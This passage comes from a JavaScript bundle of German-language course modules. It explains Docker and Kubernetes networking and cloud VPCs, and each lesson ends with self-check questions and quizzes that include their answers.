<p>Jeder Docker-Container läuft in einem eigenen <strong>Netzwerk-Namespace</strong>: Er hat sein eigenes <code>eth0</code>, seine eigene IP und sein eigenes <code>localhost</code>. Standardmäßig steckt Docker ihn ins <strong>Bridge</strong>-Netz <code>docker0</code>, einen virtuellen Switch auf dem Host, meist mit 172.17.0.0/16. Der Host übersetzt diesen privaten Bereich per NAT nach außen, genau wie ein Heimrouter.</p>
<pre class="code"><span class="k">$</span> docker run -d --name web -p 8080:80 nginx
<span class="k">$</span> docker inspect -f '{{.NetworkSettings.IPAddress}}' web
<span class="c">172.17.0.2</span></pre>
${n("Der Host ist ein Mehrfamilienhaus mit einer Adresse. <code>-p 8080:80</code> ist das Klingelschild: „Bei 8080 klingeln, um die Wohnung mit der Tür 80 zu erreichen.“")}

<h2 id="ports">Ports veröffentlichen</h2>
<p>Von außen erreicht niemand 172.17.0.2. <code>-p 8080:80</code> sagt Docker, dass Port 8080 des Hosts an Port 80 im Container weitergeleitet wird (Portweiterleitung, DNAT). Format: <code>host:container</code>.</p>
${r("<code>-p 5432:5432</code> veröffentlicht auf <em>allen</em> Schnittstellen des Hosts, und Dockers Regeln können eine Host-Firewall wie ufw umgehen. Für etwas, das nur der Host erreichen soll, schreib <code>-p 127.0.0.1:5432:5432</code>.")}

<h2 id="dns">Container sprechen miteinander</h2>
<p>In einem <strong>eigenen Netzwerk</strong> (<code>docker network create app</code>, oder automatisch in jedem Docker-Compose-Projekt) betreibt Docker einen kleinen DNS-Server: Container erreichen einander <strong>über ihren Namen</strong>. Der Container <code>web</code> verbindet sich mit <code>db:5432</code>, und dafür muss kein Port veröffentlicht werden.</p>
<pre class="code"><span class="c"># compose.yaml</span>
services:
  web: { image: myapp, ports: [<span class="s">"8080:80"</span>] }   <span class="c"># von außen erreichbar</span>
  db:  { image: postgres }                    <span class="c"># nur intern als db:5432 erreichbar</span></pre>

<h2 id="k8s">Kubernetes: Pods und Services</h2>
<p>Kubernetes fasst Container zu <strong>Pods</strong> zusammen. Jeder Pod bekommt eine eigene IP, und jeder Pod erreicht jeden anderen ohne NAT, über alle Knoten hinweg. Ein <strong>CNI-Plugin</strong> (Calico, Cilium, Flannel …) baut dieses flache Netz.</p>
<p>Pods kommen und gehen und wechseln dabei ihre IP, deshalb spricht man sie nie direkt an. Ein <strong>Service</strong> liefert eine feste virtuelle IP und einen DNS-Namen (<code>db.shop.svc.cluster.local</code>) und verteilt die Last auf die Pods mit passenden Labels.</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Service-Typ</th><th>Erreichbar von</th></tr>
<tr><td><code>ClusterIP</code> (Standard)</td><td>nur innerhalb des Clusters</td></tr>
<tr><td><code>NodePort</code></td><td>einem Port (30000–32767) auf jedem Knoten</td></tr>
<tr><td><code>LoadBalancer</code></td><td>einem externen Load Balancer des Cloud-Anbieters</td></tr>
</table></div>

<h2 id="ingress">Ingress: ein Eingang für HTTP</h2>
<p>Statt eines Load Balancers pro Service ist ein <strong>Ingress</strong> (oder die neuere Gateway API) ein L7-Router: <code>shop.example/</code> geht an den Service <code>web</code>, <code>shop.example/api</code> an <code>api</code>, und TLS wird an einer Stelle beendet. <strong>NetworkPolicies</strong> sind die Firewall: „Nur Pods mit dem Label <code>app=web</code> dürfen mit <code>db</code> auf 5432 sprechen.“</p>

${e("Wie ein Service wirklich funktioniert: kube-proxy",`
<p>Eine ClusterIP existiert auf keiner Schnittstelle. <strong>kube-proxy</strong> (oder eBPF bei Cilium) schreibt auf jedem Knoten NAT-Regeln: Ein Paket an 10.96.12.7:5432 wird auf eine der echten Pod-IPs umgeschrieben, zufällig ausgewählt. Die Service-IP ist ein Versprechen, das Firewall-Regeln einlösen.</p>`)}
`,checks:[{after:"docker",q:"Was ist localhost in einem Docker-Container?",a:["Der Host-Rechner","Der Container selbst","Der Docker Hub"],c:1,why:"Jeder Container hat einen eigenen Netzwerk-Namespace, localhost ist also nur der Container."},{after:"ports",q:"Wie veröffentlichst du einen Datenbank-Port so, dass nur der Host ihn erreicht?",a:["-p 5432:5432","-p 127.0.0.1:5432:5432","-p 0.0.0.0:5432"],c:1,why:"Die Bindung an 127.0.0.1 hält ihn vom Netz fern; ein einfaches -p veröffentlicht auf allen Schnittstellen."},{after:"dns",q:"Brauchen Container im selben Compose-Netz veröffentlichte Ports, um miteinander zu sprechen?",a:["Nein, sie erreichen sich direkt über den Namen","Ja, immer","Nur für Datenbanken"],c:0,why:"Veröffentlichen braucht man nur für Verkehr von außerhalb des Hosts."},{after:"k8s",q:"Warum spricht man Kubernetes-Pods nicht über ihre IP an?",a:["Pods haben keine IP","Es ist verboten","Pods kommen und gehen und wechseln ihre IP"],c:2,why:"Deshalb stellt ein Service eine feste IP und einen Namen davor."},{after:"ingress",q:"Was ist die Firewall zwischen Pods?",a:["Ingress","NetworkPolicy","ClusterIP"],c:1,why:"Eine NetworkPolicy legt fest, welche Pods mit welchen auf welchen Ports sprechen dürfen."}],quiz:[{q:"Was macht `docker run -p 8080:80 nginx`?",a:["Container-Port 8080 auf Host-Port 80","Host-Port 8080 wird an Container-Port 80 weitergeleitet","Öffnet beide Ports am Internet-Router","Begrenzt nginx auf 80 Verbindungen"],c:1,why:"Das Format ist host:container, also leitet Port 8080 des Hosts an Port 80 im Container weiter."},{q:"Wie erreicht der Web-Container in Docker Compose den Datenbank-Service `db`?",a:["Nur über einen veröffentlichten Port auf dem Host","Über den Namen db im gemeinsamen Netz","Über 127.0.0.1","Ohne Kubernetes gar nicht"],c:1,why:"Eigene Netzwerke haben eingebautes DNS, Service-Namen werden zu Container-IPs aufgelöst."},{q:"Welches Kubernetes-Objekt liefert eine feste IP und einen Namen vor wechselnden Pods?",a:["Deployment","Service","ConfigMap","Namespace"],c:1,why:"Ein Service behält eine feste virtuelle IP und einen DNS-Namen und verteilt auf passende Pods."},{q:"Welcher Service-Typ ist nur innerhalb des Clusters erreichbar?",a:["LoadBalancer","NodePort","ClusterIP","Ingress"],c:2,why:"ClusterIP, der Standard, ist eine interne virtuelle IP."}]},{id:"cloud-vpc",level:"pro",icon:"☁️",color:"#8b7bff",minutes:13,title:"Cloud-Netzwerke: VPCs",summary:"Dein eigenes privates Netz in der Cloud: Subnetze, Routing-Tabellen, Internet- und NAT-Gateways, Security Groups.",body:`
<h2 id="vpc">Ein Rechenzentrum aus Software</h2>
<p>In AWS, Azure („VNet“) oder Google Cloud steckst du keine Kabel. Du legst eine <strong>VPC</strong> (Virtual Private Cloud) an: ein abgeschottetes privates Netz mit einem Adressbereich deiner Wahl, zum Beispiel <code>10.0.0.0/16</code>. Alles, was du baust, lebt darin, und der Verkehr anderer sieht es nicht.</p>
${n("Eine VPC ist ein eingezäuntes Grundstück. Subnetze sind die Gebäude darauf, Routing-Tabellen die Wegweiser und Gateways die Tore im Zaun.")}

<h2 id="subnets">Öffentliche und private Subnetze</h2>
<p>Du teilst die VPC in <strong>Subnetze</strong>, jedes in einer <strong>Availability Zone</strong> (einem eigenen Rechenzentrum). Ob ein Subnetz „öffentlich“ ist, hängt nur an seiner Routing-Tabelle:</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Subnetz</th><th>Routing-Tabelle</th><th>Typischer Inhalt</th></tr>
<tr><td>öffentlich 10.0.1.0/24</td><td><code>0.0.0.0/0 → Internet-Gateway</code></td><td>Load Balancer, Bastion-Host</td></tr>
<tr><td>privat 10.0.2.0/24</td><td><code>0.0.0.0/0 → NAT-Gateway</code></td><td>App-Server</td></tr>
<tr><td>isoliert 10.0.3.0/24</td><td>nur die lokale VPC-Route</td><td>Datenbanken</td></tr>
</table></div>

<h2 id="gateways">Gateways</h2>
<ul>
<li><strong>Internet-Gateway</strong> (IGW): Internetzugang in beide Richtungen für Instanzen mit öffentlicher IP.</li>
<li><strong>NAT-Gateway</strong>: Private Instanzen können nach außen (Updates, APIs), aber von außen kann niemand eine Verbindung hinein aufbauen. Das ist das NAT des Heimrouters als Dienst.</li>
<li><strong>Peering, Transit Gateway, VPN</strong>: verbinden VPCs miteinander oder mit deinem Büro.</li>
</ul>

<h2 id="sg">Security Groups und Netzwerk-ACLs</h2>
<p>Eine <strong>Security Group</strong> ist eine zustandsbehaftete Firewall an jeder Instanz: Du listest nur auf, was <em>hinein darf</em> (zum Beispiel TCP 443 von überall, TCP 5432 nur von der Security Group der App-Server), und Antworten sind automatisch erlaubt. <strong>Netzwerk-ACLs</strong> sitzen am Subnetz, sind zustandslos und haben nummerierte Erlauben- und Verweigern-Regeln.</p>
${r("Der klassische Cloud-Einbruch ist kein raffinierter Hack, sondern eine Security Group, die <code>0.0.0.0/0</code> auf SSH oder einen Datenbank-Port erlaubt. Verweise lieber auf andere Security Groups statt auf breite IP-Bereiche.")}

${e("Adressbereiche planen",`
<p>Wähle VPC-Bereiche, die sich nicht mit deinem Büro oder anderen VPCs überschneiden, die du irgendwann verbinden könntest: Überlappende Bereiche lassen sich nicht zueinander routen. Lass Platz: ein /16 pro VPC, aufgeteilt in /20- oder /24-Subnetze, ist üblich. Die Cloud reserviert in jedem Subnetz ein paar Adressen (AWS: die ersten vier und die letzte).</p>`)}
`,checks:[{after:"vpc",q:"Was ist eine VPC?",a:["Dein eigenes abgeschottetes Netz in der Cloud","Ein virtueller Server","Eine Regel der Cloud-Firewall"],c:0,why:"Du wählst ihren Adressbereich und baust alles darin auf."},{after:"subnets",q:"Wo liegen Datenbanken typischerweise?",a:["Öffentliches Subnetz","Privates Subnetz mit NAT","Isoliertes Subnetz nur mit lokaler Route"],c:2,why:"Datenbanken brauchen gar kein Internet; nur die App-Server sprechen mit ihnen."},{after:"gateways",q:"Welches Gateway gibt Instanzen mit öffentlicher IP Internet in beide Richtungen?",a:["NAT-Gateway","Internet-Gateway","Transit-Gateway"],c:1,why:"Das NAT-Gateway erlaubt nur ausgehend; das Internet-Gateway geht in beide Richtungen."},{after:"sg",q:"Was ist der klassische Sicherheitsfehler in der Cloud?",a:["Eine Security Group, die SSH oder einen Datenbank-Port für 0.0.0.0/0 öffnet","Zu viele Subnetze","Ein NAT-Gateway nutzen"],c:0,why:"Erlaube nur das Nötige, am besten mit Verweis auf andere Security Groups."}],quiz:[{q:"Was macht ein Subnetz in einer VPC „öffentlich“?",a:["Sein Name","Eine Route 0.0.0.0/0 zu einem Internet-Gateway","Ein /24-Präfix","Ein laufender Webserver"],c:1,why:"Öffentlich heißt: Die Routing-Tabelle des Subnetzes schickt Internetverkehr an das Internet-Gateway."},{q:"App-Server in einem privaten Subnetz sollen Updates laden, aber nicht aus dem Internet erreichbar sein. Was brauchen sie?",a:["Eine Route zum Internet-Gateway","Eine Route zum NAT-Gateway","Je eine öffentliche IP","Ein größeres Subnetz"],c:1,why:"Ein NAT-Gateway erlaubt ausgehende Verbindungen und blockiert unaufgeforderte eingehende."},{q:"Wie gehen Security Groups mit Antwortverkehr um?",a:["Antworten muss man ausdrücklich erlauben","Sie sind zustandsbehaftet: Antworten sind automatisch erlaubt","Antworten laufen immer über NAT","Sie blockieren alle Antworten"],c:1,why:"Security Groups verfolgen Verbindungen, also ist der Rückverkehr einer erlaubten Verbindung zugelassen."},{q:"Warum sollten zwei VPCs, die du verbinden willst, nicht beide 10.0.0.0/16 nutzen?",a:["Es kostet mehr","Überlappende Bereiche lassen sich nicht zueinander routen","AWS verbietet es","DNS geht kaputt"],c:1,why:"Ein Router kann nicht unterscheiden, auf welcher Seite 10.0.1.5 liegt, wenn beide Netze denselben Bereich nutzen."}]},...a,...d,...o];export{h as MODULES_DE};
